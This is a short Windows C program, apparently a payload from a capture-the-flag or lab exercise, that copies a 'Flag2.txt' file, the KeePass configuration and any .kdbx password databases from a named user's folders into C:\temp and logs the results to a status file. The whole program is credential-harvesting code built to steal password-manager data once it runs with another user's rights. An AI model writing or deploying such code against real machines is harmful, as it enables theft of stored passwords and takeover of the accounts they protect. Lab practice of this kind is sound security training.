#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>
#include <string.h>

int main(void) {
    char user[256] = "unknown";
    DWORD size = sizeof(user);
    GetUserNameA(user, &size);
    BOOL copied = CopyFileA("C:\\Users\\chajoh\\Desktop\\Flag2.txt", "C:\\temp\\flag2.txt", FALSE);
    DWORD error = copied ? 0 : GetLastError();
    BOOL config = CopyFileA("C:\\Users\\chajoh\\AppData\\Roaming\\KeePass\\KeePass.config.xml", "C:\\temp\\KeePass.config.xml", FALSE);
    FILE *log = fopen("C:\\temp\\service_status.txt", "w");
    if (log) {
        fprintf(log, "user=%s copied=%d error=%lu config=%d\n", user, copied, error, config);
        WIN32_FIND_DATAA entry;
        HANDLE search = FindFirstFileA("C:\\Users\\chajoh\\Documents\\*", &entry);
        if (search != INVALID_HANDLE_VALUE) {
            do {
                size_t length = strlen(entry.cFileName);
                if (length >= 5 && _stricmp(entry.cFileName + length - 5, ".kdbx") == 0) {
                    char path[MAX_PATH];
                    snprintf(path, sizeof(path), "C:\\Users\\chajoh\\Documents\\%s", entry.cFileName);
                    BOOL database = CopyFileA(path, "C:\\temp\\database.kdbx", FALSE);
                    fprintf(log, "database=%d error=%lu\n", database, database ? 0 : GetLastError());
                }
            } while (FindNextFileA(search, &entry));
            FindClose(search);
        }
        fclose(log);
    }
    return 0;
}
